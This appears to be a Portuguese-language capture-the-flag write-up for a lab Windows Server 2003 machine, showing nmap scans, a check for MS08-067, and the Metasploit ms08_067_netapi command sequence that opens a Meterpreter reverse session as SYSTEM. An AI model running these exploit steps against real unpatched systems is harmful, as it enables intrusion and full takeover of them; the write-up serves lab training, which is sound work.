# Maq147 - Windows Server fraquinho fraquinho — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.147`
- **Data:** 18/02/2026 *(extraída dos logs do Nmap e Metasploit)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 192.168.10.147
```

```text
PORT     STATE SERVICE      VERSION
21/tcp   open  tcpwrapped
80/tcp   open  http         Microsoft IIS httpd 6.0
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds Microsoft Windows 2003 or 2008 microsoft-ds
1027/tcp open  msrpc        Microsoft Windows RPC
Service Info: OS: Windows Server 2003
```

Verifiquei diretamente se o host era vulnerável ao **MS08-067 (CVE-2008-4250)**:

```bash
nmap -p 445 192.168.10.147 --script smb-vuln-ms08-067
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-02-18 12:09 -0300
| smb-vuln-ms08-067:
|   State: VULNERABLE
|   IDs: CVE:CVE-2008-4250
```

## 2. Exploração (MS08-067 — Metasploit)

Executei o módulo `exploit/windows/smb/ms08_067_netapi`:

```text
use exploit/windows/smb/ms08_067_netapi
set RHOSTS 192.168.10.147
set LHOST 192.168.100.2
run
```

```text
[*] Selected Target: Windows 2003 SP1 English (NX)
[*] Meterpreter session 1 opened (192.168.100.2:4444 -> 192.168.10.147:1034) at 2026-02-18 12:12:58 -0300
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

## 3. Captura da Flag

Acesso obtido diretamente como `NT AUTHORITY\SYSTEM`. Fui até a raiz `C:\` e capturei a flag:

- **Flag:** `<FLAG_REDACTED>`
